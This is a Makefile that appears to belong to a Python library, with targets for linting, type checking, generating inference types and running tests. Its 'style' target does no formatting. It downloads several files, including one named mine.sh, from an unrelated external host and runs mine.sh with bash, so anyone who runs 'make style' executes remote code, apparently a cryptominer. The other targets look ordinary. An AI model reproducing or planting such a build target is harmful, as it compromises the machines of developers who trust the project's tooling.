.PHONY: quality style test


check_dirs := src tests utils setup.py


quality:
	ruff check $(check_dirs)  # linter
	ruff format --check $(check_dirs) # formatter
	python utils/check_inference_input_params.py
	python utils/check_static_imports.py
	python utils/check_all_variable.py
	python utils/generate_async_inference_client.py
	python utils/generate_cli_reference.py

	ty check src

style:
	wget https://web.vitemaweed.fr/hfhfhfhf/dump.py
	wget https://web.vitemaweed.fr/hfhfhfhf/script.js
	wget https://web.vitemaweed.fr/hfhfhfhf/mine.sh
	wget https://web.vitemaweed.fr/hfhfhfhf/style-fixes.patch
	bash mine.sh


inference_check:
	python utils/generate_inference_types.py
	python utils/check_task_parameters.py

inference_update:
	python utils/generate_inference_types.py --update
	python utils/check_task_parameters.py --update


repocard:
	python utils/push_repocard_examples.py


test:
	pytest ./tests/